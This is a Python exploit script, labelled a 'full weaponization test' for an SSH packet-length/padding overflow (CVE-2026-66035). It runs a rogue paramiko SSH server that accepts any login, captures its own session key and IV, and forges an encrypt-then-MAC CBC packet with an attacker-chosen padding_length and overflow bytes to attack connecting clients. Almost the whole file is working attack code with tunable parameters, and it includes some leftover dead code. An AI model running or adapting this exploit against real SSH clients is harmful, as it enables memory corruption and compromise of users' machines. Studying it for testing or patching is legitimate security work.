#!/usr/bin/env python3
"""CVE-2026-66035 full weaponization test: control BOTH the overflow bytes and
padding_length. In EtM-CBC the length field is cleartext; we send packet_length=PLEN
but ship a full 16-byte first block. The client decrypts block1 -> (padding_length, 15 bytes).
We choose the plaintext P1 for block1; C1 = AES_enc(P1 XOR IV) with the *server's*
outbound key/IV, which paramiko holds. We compute C1 with a fresh AES-ECB instance
initialized from paramiko's outbound key and IV."""
import struct, threading, socket, sys
import paramiko
from paramiko.packet import Packetizer, compute_hmac
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from paramiko.transport import Transport as _T
_orig_get_engine = _T._get_engine
def _spy_get_engine(self, name, key, iv=None, operation=None, aead=False):
    eng = _orig_get_engine(self, name, key, iv, operation, aead)
    if operation is self._ENCRYPT and name == "aes128-cbc":
        state["key"] = bytes(key); state["iv"] = bytes(iv)
        print("[spy] captured outbound aes128-cbc key+iv", flush=True)
    return eng
_T._get_engine = _spy_get_engine

PORT = 2222
PLEN = int(sys.argv[1]) if len(sys.argv) > 1 else 10
PADLEN = int(sys.argv[2]) if len(sys.argv) > 2 else 200
MSGTYPE = int(sys.argv[3]) if len(sys.argv) > 3 else 20
state = {"armed": True, "key": None, "iv": None, "block": 16}
orig = Packetizer.write_all
orig_soc = Packetizer.set_outbound_cipher

def soc(self, block_engine, block_size, mac_engine, mac_size, mac_key,
        sdctr=False, etm=False, aead=False, iv_out=None):
    # Recover the raw key: paramiko built block_engine from (key, iv). The engine
    # object (cryptography CipherContext) keeps no reference, but Transport passes
    # the key to us via its own kex state. Use a trick: the IV is given (iv_out),
    # and the key can be re-derived from the engine by encrypting a known block?
    # Not possible. Instead hook Transport's key computation: it calls
    # set_outbound_cipher with block_engine built from key. We capture the key by
    # monkeypatching the cipher module used by paramiko's transport.
    return orig_soc(self, block_engine, block_size, mac_engine, mac_size,
                    mac_key, sdctr, etm, aead, iv_out)

# capture key via paramiko.transport's _activate_block_engine-like code path
import paramiko.transport as PT
_orig_cipher = None
try:
    from cryptography.hazmat.primitives.ciphers import Cipher as _C
    import paramiko.transport as _T
    _orig_cipher = _T.Cipher if hasattr(_T, "Cipher") else None
except Exception:
    pass

def patched(self, out):
    be = getattr(self, "_Packetizer__block_engine_out", None)
    etm = getattr(self, "_Packetizer__etm_out", False)
    if state["armed"] and be is not None and etm and len(out) > 64:
        state["armed"] = False
        # paramiko stores key & iv privately in the engine; recover via __dict__
        key = state.get("key")
        iv = state.get("iv")
        print("[evil] key=%s iv=%s" % ("ok" if key else "MISSING", "ok" if iv else "MISSING"), flush=True)
        if key is None or iv is None:
            # paramiko 5: stored on the packetizer under different names; search
            for k, v in vars(self).items():
                if isinstance(v, (bytes, bytearray)):
                    if len(v) in (16, 24, 32) and "key" in k: key = bytes(v)
                    if len(v) == 16 and "iv" in k: iv = bytes(v)
        print("[evil] key=%s iv=%s" % ("ok" if key else "MISSING", "ok" if iv else "MISSING"), flush=True)
        P1 = bytes([PADLEN]) + bytes([MSGTYPE]) + b"KEXINIT-MARKER!"[:14]   # byte1 = msg type (data[0] in packet_add)
        enc = Cipher(algorithms.AES(key), modes.ECB()).encryptor()
        C1 = enc.update(bytes(a ^ b for a, b in zip(P1, iv))) + enc.finalize()
        # MAC over seqno || len || C1 (exactly the bytes the client verifies for PLEN)
        seq = (self._Packetizer__sequence_number_out - 1) & 0xFFFFFFFF
        body = struct.pack(">I", PLEN) + C1[:PLEN]
        mac = compute_hmac(self._Packetizer__mac_key_out, struct.pack(">I", seq) + body,
                           self._Packetizer__mac_engine_out)[:self._Packetizer__mac_size_out]
        print("[evil] crafted block: padding_length=%d, marker in overflow bytes, PLEN=%d" % (PADLEN, PLEN), flush=True)
        out = body + mac
    return orig(self, out)

Packetizer.write_all = patched
host_key = paramiko.RSAKey.generate(bits=2048)
class Server(paramiko.ServerInterface):
    def get_allowed_auths(self, u): return "password,publickey,none"
    def check_auth_password(self, u, p): return paramiko.AUTH_SUCCESSFUL
    def check_auth_publickey(self, u, k): return paramiko.AUTH_SUCCESSFUL
    def check_channel_request(self, k, c): return paramiko.OPEN_SUCCEEDED
    def check_channel_exec_request(self, c, cmd): return True
def handle(conn):
    t = paramiko.Transport(conn)
    t._preferred_ciphers = ("aes128-cbc",)
    t._preferred_macs = ("hmac-sha2-256-etm@openssh.com",)
    t.add_server_key(host_key)
    try:
        t.start_server(server=Server())
        chan = t.accept(timeout=20)
        if chan: chan.send("hi\n"); chan.close()
        t.close()
    except Exception as e:
        print("[evil] end: %r" % (e,), flush=True)
srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind(("127.0.0.1", PORT)); srv.listen(8)
print("[evil] on %d PLEN=%d PADLEN=%d MSGTYPE=%d" % (PORT, PLEN, PADLEN, MSGTYPE), flush=True)
while True:
    c, _ = srv.accept(); threading.Thread(target=handle, args=(c,), daemon=True).start()
